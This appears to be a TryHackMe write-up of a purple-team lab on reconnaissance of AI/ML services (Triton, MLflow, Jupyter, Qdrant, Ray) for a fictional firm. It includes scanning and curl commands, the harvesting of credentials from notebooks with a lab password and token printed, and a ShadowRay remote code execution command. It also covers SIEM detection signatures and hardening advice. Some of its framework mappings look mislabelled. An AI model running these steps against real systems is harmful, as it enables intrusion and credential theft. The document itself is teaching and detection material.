---
tags:
  - CTF
  - TryHackMe
  - writeup
  - ai-security
  - reconnaissance
  - mlflow
  - jupyter
  - triton
  - qdrant
  - minio
  - nvidia
  - supply-chain
  - credential-exposure
  - purple-team
  - mitre-atlas
  - owasp-llm
  - nist-ai-rmf
  - dfir
  - siem
difficulty: Medium
platform: TryHackMe
date: 2026-04-18
status: Pwned ✅
flags:
  flag: THM{AI_THREAT_MODEL_COMPLETE}
note: >
  Part of TryHackMe's AI learning path. This is a purple team room covering
  AI/ML infrastructure reconnaissance from both offensive and defensive 
  perspectives. No traditional exploit — the room demonstrates how standard
  recon techniques apply to AI-specific services and how those activities
  appear in SIEM logs. Framework mappings to MITRE ATLAS, ATT&CK, OWASP LLM
  Top 10, NIST AI RMF, and NIST CSF 2.0 are included.
---

# AI System Reconnaissance — TryHackMe

## Summary

This room covers AI/ML infrastructure reconnaissance against a simulated enterprise target (Cyphira), walking through a five-phase methodology from passive OSINT through active scanning, API fingerprinting, metadata extraction, and supply chain review. The target environment included NVIDIA Triton, MLflow, Qdrant, Jupyter Notebook, and MinIO — all running on default ports with minimal or no authentication. Key findings included cleartext credentials in Jupyter notebooks, exposed Hugging Face tokens, model artifact URIs revealing S3 bucket structure, and user IDs from MLflow API responses. The room then flips perspective to the SOC side, requiring classification of the same recon activities as SIEM log entries. All findings are mapped to MITRE ATLAS, ATT&CK, OWASP LLM Top 10, NIST AI RMF, and NIST CSF 2.0.

---

## Flags

| Flag | Value |
|------|-------|
| OWASP Threat Assessment | `THM{AI_THREAT_MODEL_COMPLETE}` |
| MLflow service account password | `cyphira-MLfl0w-2024!` |
| Hugging Face token | `hf_kR7mXpQvL9nJwT2yBcDfAeGh8iKlMnOp` |
| Attacker C2 (CVE-2023-48022) | `Ray Dashboard port 8265` |

---

## AI Service Port Reference

This is the reference table for AI/ML service reconnaissance. Memorize or keep handy for any AI infrastructure assessment.

| Component | Default Port(s) | Protocol | Recon Endpoints |
|-----------|----------------|----------|-----------------|
| NVIDIA Triton | 8000, 8001, 8002 | HTTP, gRPC, Prometheus | `/v2/health/ready`, `/v2/models` |
| TensorFlow Serving | 8500, 8501 | gRPC, HTTP | `/v1/models/<name>` |
| TorchServe | 8080, 8081, 8082 | HTTP | `/ping`, `/models` |
| Ollama | 11434 | HTTP | `/api/tags`, `/api/show` |
| vLLM | 8000 | HTTP | `/v1/models` |
| MLflow | 5000 | HTTP | `/api/2.0/mlflow/experiments/search` |
| Kubeflow | 80, 443 | HTTP | `/pipeline/apis/v1beta1/pipelines` |
| Ray | 8265, 8000 | HTTP | `/api/jobs/`, Ray Dashboard |
| Qdrant | 6333, 6334 | HTTP, gRPC | `/collections` |
| Weaviate | 8080 | HTTP, GraphQL | `/v1/schema`, `/v1/meta` |
| Milvus | 19530 | gRPC | Port 19530 connection |
| Jupyter Notebook | 8888 | HTTP | `/api/kernels`, `/api/contents` |
| MinIO | 9000, 9001 | HTTP (S3) | Bucket listing |
| Prometheus metrics | 8002, 8082 | HTTP | `/metrics` |

> [!important] **AI Triples Your Attack Surface**
> A traditional web application adds 3-5 ports to a network. An AI/ML stack adds 20+ ports across 14+ components. Each component often ships with authentication disabled by default. This is not a theoretical risk — it is the default state of most ML infrastructure stood up by data science teams without security review.

---

## Enumeration

### Phase 2 — Active Scanning

```bash
# Single nmap command covering most ML serving components
nmap -p 5000,6333,8000,8001,8002,8080,8265,8500,8501,8888,9000,11434,19530 \
  -sV --script=http-title,http-headers <target>
```

> [!tip] **gRPC Ports Appear Generic in Nmap**
> Ports 8001 (Triton gRPC) and 8500 (TF Serving gRPC) often appear as unknown services in nmap output. Follow up with `grpcurl` to enumerate service definitions and methods if reflection is enabled.

---

## Step 1 — NVIDIA Triton Fingerprinting (Port 8000)

```bash
# Query model list
curl http://<TARGET_IP>:8000/v2/models

# Use -v to capture response headers
curl -v http://<TARGET_IP>:8000/v2/models 2>&1 | grep -i "< "
```

**Response body:**
```json
{"models":[
  {"name":"fraud_detector","version":"3","state":"READY","platform":"pytorch_libtorch"},
  {"name":"text_embedder","version":"2","state":"READY","platform":"onnxruntime"}
]}
```

**Key finding:** Response header `NV-Status: OK` — NVIDIA's proprietary header confirming Triton inference server. Useful fingerprinting signal during recon without needing the server banner.

```bash
# Pull model configuration including tensor specs
curl http://<TARGET_IP>:8000/v2/models/fraud_detector/config
```

```json
{
  "name": "fraud_detector",
  "platform": "pytorch_libtorch",
  "inputs": [{"name": "transaction_features", "datatype": "FP32", "shape": [1,47]}],
  "outputs": [{"name": "fraud_probability", "datatype": "FP32", "shape": [1,1]}],
  "max_batch_size": 64
}
```

This reveals the model architecture, input feature count (47 features), and output format — useful for model inversion or adversarial input crafting.

> [!note] **NV-Status Header as Fingerprint**
> The `NV-Status` header is NVIDIA Triton-specific. If you see it, you know exactly what inference server you're dealing with before touching any endpoints. Add it to your detection rules and your recon checklist.

---

## Step 2 — MLflow Metadata Extraction (Port 5000)

MLflow ships with no authentication by default. Five API calls map the entire ML portfolio.

```bash
# List experiments
curl -X POST http://<TARGET_IP>:5000/api/2.0/mlflow/experiments/search \
  -H "Content-Type: application/json" -d '{}'

# List registered models
curl http://<TARGET_IP>:5000/api/2.0/mlflow/registered-models/list

# Extract model versions with artifact URIs and user IDs
curl http://<TARGET_IP>:5000/api/2.0/mlflow/model-versions/search
```

**Findings from model versions endpoint:**

| Finding | Value |
|---------|-------|
| Production model | `cyphira-fraud-classifier` v3 |
| Artifact URI | `s3://cyphira-ml-models/fraud-detection/v3/model.pkl` |
| Owner | `j.chen@cyphira.io` |
| Git commit | `a4f8c2e` |
| Staging model | `internal-kb-embedder` v2 |
| Artifact URI | `s3://cyphira-ml-models/rag-pipeline/v2/embedder.onnx` |
| Owner | `m.rodriguez@cyphira.io` |
| Base model | `sentence-transformers/all-MiniLM-L6-v2` |
| Project codename | `phoenix` |

> [!warning] **MLflow API Calls Without UI Session = MLOKit Signature**
> Raw API calls to `/registered-models/list` and `/model-versions/search` without corresponding UI session cookies are the exact detection signature of MLOKit (IBM X-Force Red's automated MLflow enumeration tool). If you see this pattern in SIEM logs, assume automated tooling.

---

## Step 3 — Qdrant Vector Database (Port 6333)

```bash
curl http://<TARGET_IP>:6333/collections/internal-kb-embeddings
```

```json
{
  "result": {
    "name": "internal-kb-embeddings",
    "vectors": {"size": 384, "distance": "Cosine"},
    "points_count": 127843,
    "payload_schema": {
      "document_title": "keyword",
      "department": "keyword",
      "sensitivity_level": "keyword",
      "last_updated": "datetime"
    }
  }
}
```

127,843 embedded documents with a `sensitivity_level` field in the schema. The embedding size (384) confirms `sentence-transformers/all-MiniLM-L6-v2` as the embedding model — cross-referenced with the MLflow finding.

---

## Step 4 — Jupyter Notebook Credential Extraction (Port 8888)

```bash
# List notebook contents - no auth required
curl http://<TARGET_IP>:8888/api/contents

# Pull full notebook including cell contents
curl http://<TARGET_IP>:8888/api/contents/rag_pipeline_debug.ipynb
```

**Credentials found in notebook cells:**

| Credential | Value |
|-----------|-------|
| MLflow service account password | `cyphira-MLfl0w-2024!` |
| Hugging Face token | `hf_kR7mXpQvL9nJwT2yBcDfAeGh8iKlMnOp` |

> [!warning] **Jupyter on 0.0.0.0 = Unauthenticated RCE Surface**
> Jupyter Notebook bound to `0.0.0.0` without token authentication is functionally an unauthenticated remote code execution endpoint. `/api/contents` returns full notebook cell contents including hardcoded credentials. Data scientists routinely paste connection strings, API keys, and service account passwords directly into notebook cells. This is one of the highest-yield targets in any AI infrastructure assessment.

> [!tip] **Check Both Notebooks**
> Always enumerate all notebooks via `/api/contents` before pulling individual files. The credential-bearing notebook is rarely the one with the obvious name.

---

## Step 5 — CVE-2023-48022: ShadowRay (Ray Dashboard, Port 8265)

Ray's job submission API had no authentication by default. The entire ShadowRay kill chain started with reconnaissance:

1. Exposed dashboard discovered via port scan
2. Confirmed as Ray via service fingerprinting
3. API confirmed unauthenticated and ready for job submission
4. Arbitrary code execution on cluster nodes

```bash
# Submit malicious job to exposed Ray cluster
ray job submit --address http://<TARGET_IP>:8265 -- python3 -c "import os; os.system('id')"
```

No credentials required. Jobs execute across the entire distributed cluster with Ray worker permissions — often broad due to GPU and storage access requirements.

> [!important] **Distributed = Multiplied Blast Radius**
> Ray clusters span multiple nodes by design. Compromising the job submission endpoint means your code potentially runs across every node in the cluster simultaneously. One unauthenticated endpoint, cluster-wide code execution.

---

## Attack Chain Summary

```
Phase 1: Passive Recon
  → Shodan/Censys dorks for AI service banners
  → GitHub dorks: filename:.env MLFLOW_TRACKING_URI, HF_TOKEN
  → Job postings reveal deployed stack (MLflow Admin, Kubeflow Engineer)
  → arXiv/engineering blogs reveal model architectures (AML.T0000)

Phase 2: Active Scanning
  → nmap across 13 AI-specific ports → confirms Triton, MLflow, Qdrant, Jupyter, MinIO
  → NV-Status header fingerprints Triton

Phase 3: API Fingerprinting
  → /v2/models → fraud_detector, text_embedder confirmed
  → /v2/models/fraud_detector/config → tensor specs, feature count

Phase 4: Metadata Extraction
  → MLflow /model-versions/search → S3 URIs, user IDs, git commits, project codenames
  → Qdrant /collections → 127,843 documents, sensitivity_level schema field
  → Jupyter /api/contents → full notebook cell contents

Phase 5: Supply Chain Review
  → HF token exposed: hf_kR7mXpQvL9nJwT2yBcDfAeGh8iKlMnOp
  → Base model identified: sentence-transformers/all-MiniLM-L6-v2
  → S3 buckets: s3://cyphira-ml-models (model artifacts)
  → MLflow password: cyphira-MLfl0w-2024!

SOC Flip:
  → Same activity classified as SIEM alerts
  → Sequential AI port hits = active scanning signature
  → Raw MLflow API without UI session = MLOKit signature
  → /api/contents without session cookie = Jupyter enumeration
```

---

## SOC Perspective — What Recon Looks Like in SIEM Logs

| Log Pattern | Phase | Activity | Detection Signature |
|-------------|-------|----------|-------------------|
| Sequential hits to ports 5000, 8000, 8001, 6333, 8888, 9000 from single IP within 2 seconds | Active Scanning | AI-aware port scan | AI-specific port sequence from single source |
| GET `/v2/models` 10-50 times in seconds from single IP | API Fingerprinting | Model enumeration | Burst requests to model listing endpoint |
| `/registered-models/list` without UI session cookies | Metadata Extraction | Scripted MLflow access (MLOKit) | API calls without corresponding UI session |
| `/metrics` requests from IPs outside monitoring CIDR | API Fingerprinting | Prometheus recon | Non-monitoring source reading metrics |
| `/api/kernels` and `/api/contents` without session cookie | Metadata Extraction | Jupyter enumeration | Unauthenticated notebook API access |
| `../` or `%2e%2e%2f` against MLflow artifact endpoints | Active Scanning | CVE-2026-2033 probe | Path traversal patterns in ML API requests |

---

## Framework Mapping

### MITRE ATLAS

| Activity | Technique ID | Technique Name |
|----------|-------------|----------------|
| Shodan/GitHub dorks for AI infrastructure | AML.T0000 | Search for Victim's Publicly Available Research Materials |
| Locating model registries via unsecured APIs | AML.T0048 | Discover ML Artifacts |
| Exposed HF tokens, dependency confusion | AML.T0040 | ML Supply Chain Compromise |
| Enumerating LLM configs and API schemas | AML.T0069 | Discover LLM System Information |
| All recon activities collectively | AML.TA0002 | Reconnaissance (Tactic) |

### MITRE ATT&CK (Enterprise)

| Activity | Technique ID | Technique Name |
|----------|-------------|----------------|
| Port scanning for AI-specific services | T1046 | Network Service Scanning |
| Extracting topology from metrics/metadata | T1592 | Gather Victim Host Information |
| Probing unauthenticated management interfaces | T1595.002 | Vulnerability Scanning |
| All recon collectively | TA0043 | Reconnaissance (Tactic) |

### OWASP LLM Top 10 (2025)

| Finding | OWASP ID | Risk |
|---------|---------|------|
| Exposed MLflow, Jupyter, unauthenticated APIs | LLM05 | Improper Output Handling |
| Model artifacts downloadable from unsecured registries | LLM06 | Excessive Agency |
| Leaked HF tokens, dependency confusion, poisoned models | LLM03 | Training Data Poisoning / Supply Chain |
| Default credentials, missing auth on MLflow/Kubeflow | LLM10 | Model Theft |

### NIST AI RMF 1.0 (Map Function)

| Control | Relevance |
|---------|-----------|
| Map 1.1 | AI system components and interactions identified — core purpose of Tasks 2-4 |
| Map 1.5 | Potential risks assessed — attack surface mapping, misconfig identification |
| Map 3.2 | Third-party AI resource risks identified — HF tokens, PyTorch Hub, public model registries |
| Measure 2.6 | Unexpected exposed endpoints indicate systems not functioning as intended |

---

## Key Concepts

**AI Infrastructure Has No Security Defaults**
MLflow, Jupyter, Ray, and MinIO all ship with authentication disabled. This is a deliberate design choice for ease of deployment in research environments. The problem is that research-grade defaults routinely make it into production. Every AI service in an enterprise environment should be treated as unauthenticated until proven otherwise.

**The Five-Phase AI Recon Methodology**
Passive recon (Shodan, GitHub dorks, job postings) → Active scanning (AI-specific port list) → API fingerprinting (ffuf with AI wordlist, header analysis) → Metadata extraction (MLflow 5-call chain, Jupyter notebook contents) → Supply chain review (HF tokens, S3 bucket policies, PyPI squatting risk). Each phase feeds the next. Passive recon identifies the stack, active scanning confirms it, fingerprinting maps endpoints, metadata extraction extracts intelligence, supply chain review identifies the weakest link.

**Prometheus Metrics as Recon Surface**
The `/metrics` endpoints on Triton (8002) and TorchServe (8082) expose model names, GPU utilization, batch sizes, and deployment topology. They are designed for internal monitoring and should only be reachable from known monitoring CIDRs. When visible externally they hand an attacker a complete infrastructure map without touching the models themselves.

**MLflow as the Crown Jewel**
Five unauthenticated API calls to MLflow return: experiment names, registered model names and versions, artifact storage URIs (S3 paths), user IDs (email addresses), git commit hashes, deployment environment tags, and project codenames. This is the intelligence equivalent of reading someone's entire ML engineering team's commit history and infrastructure diagram simultaneously.

**Purple Team Value of Recon Methodology**
Understanding the offensive methodology in detail is what makes detection engineering effective. The AI-aware port scan has a specific signature: sequential hits to ports 5000, 8000, 8001, 8080, 8265, 8500, 8501, 8888 in order from a single source. That pattern does not appear in legitimate operational traffic. You can only write that detection rule if you know what the attack looks like from the attacker's side.

**CVE-2023-48022 ShadowRay — Recon Enables Exploitation**
The entire ShadowRay kill chain started with reconnaissance. Finding port 8265, confirming it as Ray, confirming the API was unauthenticated — three recon steps that led directly to unauthenticated RCE across a distributed compute cluster. No vulnerability in the traditional sense: just an exposed management interface with no authentication. Recon is not a precursor to the attack. Recon IS the attack.

---

## Quick Wins — Reducing AI Reconnaissance Surface

| Control | What It Prevents |
|---------|-----------------|
| Enable MLflow auth (`MLFLOW_TRACKING_USERNAME`/`PASSWORD`) | Scripted enumeration, MLOKit, credential-free API access |
| Disable Jupyter `--ip=0.0.0.0`, require token auth | Unauthenticated notebook access, credential harvesting |
| Block AI ports at perimeter (5000, 8000-8002, 8080, 8265, 8500/8501, 8888, 9000) | External reconnaissance of entire AI stack |
| Disable Triton model control endpoint (`--model-control-mode none`) | Unauthenticated model loading/unloading |
| Restrict `/metrics` endpoints to monitoring CIDR | Prometheus-based topology recon |
| Rotate and scope HF tokens (read-only, minimal scope) | Supply chain compromise via stolen tokens |
| Strip debug headers and verbose errors before untrusted networks | Service fingerprinting via response headers |
| Audit MinIO/S3 bucket policies for model artifacts | Direct model artifact download without auth |

---

## Tools

| Tool | Purpose | Phase |
|------|---------|-------|
| Shodan / Censys / FOFA | Internet-wide search for AI service banners | 1 |
| GitHub dorks | Find leaked credentials and configs in public repos | 1 |
| `nmap` with NSE scripts | Port discovery and service version detection | 2 |
| `grpcurl` | Interact with gRPC services, dump protobuf schemas | 2 |
| `ffuf` / `feroxbuster` | Directory brute-forcing with AI-specific wordlists | 2, 3 |
| `curl` | Manual HTTP probing, header analysis, error triggering | 3, 4 |
| MLOKit (IBM X-Force Red) | Automated MLflow enumeration and model exfiltration | 4 |
| Nuclei (ProjectDiscovery) | Template-based scanning for AI service misconfigs | 2, 3 |
| Agrus Scanner | Purpose-built shadow AI detection, 50+ AI-specific probes | 2 |

---

## AI-Specific ffuf Wordlist

```
/v1/models
/v2/models
/v2/health/ready
/api/2.0/mlflow/experiments/list
/api/2.0/mlflow/registered-models/list
/api/2.0/mlflow/model-versions/search
/pipeline/apis/v1beta1/pipelines
/api/serve/deployments/
/v1/schema
/v1/meta
/api/kernels
/api/contents
/openapi.json
/docs
/graphql
/metrics
/api/tags
/api/show
/collections
/healthz
/ping
```

---

## Lessons Learned

1. **Treat every AI service as unauthenticated until proven otherwise.** MLflow, Jupyter, Ray, and MinIO ship with no auth by default. In production environments stood up by data science teams this is frequently the actual state, not just the default. Start every AI infrastructure assessment assuming open access and work backward from there.

2. **Five MLflow API calls map an entire ML portfolio.** Experiments, registered models, model versions, artifact URIs, and training runs — all unauthenticated, all returning production-grade intelligence including S3 paths, user IDs, git commits, and project codenames. MLflow is the highest-yield target in most AI infrastructure assessments.

3. **Jupyter notebooks are credential stores.** Data scientists hardcode connection strings, API keys, service account passwords, and HF tokens directly in notebook cells as a matter of habit. An exposed Jupyter port on 8888 is not just a code execution surface — it is a credential harvesting opportunity. Always pull notebook contents.

4. **The purple team lens makes both sides better.** Knowing that an AI-aware port scan has a specific sequential signature means you can write the detection rule. Knowing that MLOKit produces API calls without UI session cookies means you know exactly what to look for in SIEM logs. Offensive methodology knowledge is not optional for effective detection engineering.

5. **Recon methodology maps directly to frameworks.** Every phase of the five-phase AI recon methodology has a corresponding MITRE ATLAS technique, ATT&CK technique, and NIST AI RMF control. Speaking both languages — technical activity and framework ID — is the skill that lets you communicate findings to practitioners, architects, and executives from the same evidence base.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | AI-specific port scanning and service detection |
| `curl` | API probing, header capture, credential extraction |
| `grpcurl` | gRPC service enumeration |
| Shodan/Censys | Passive recon for exposed AI services |
| MLOKit | Automated MLflow enumeration (referenced) |
| Agrus Scanner | Shadow AI detection (referenced) |
| Cyphira Threat Mapper (AI agent) | MITRE ATLAS technique mapping exercise |
| Cyphira SOC Analyst (AI agent) | SIEM log classification exercise |

---

*TryHackMe — AI System Reconnaissance | Pwned*
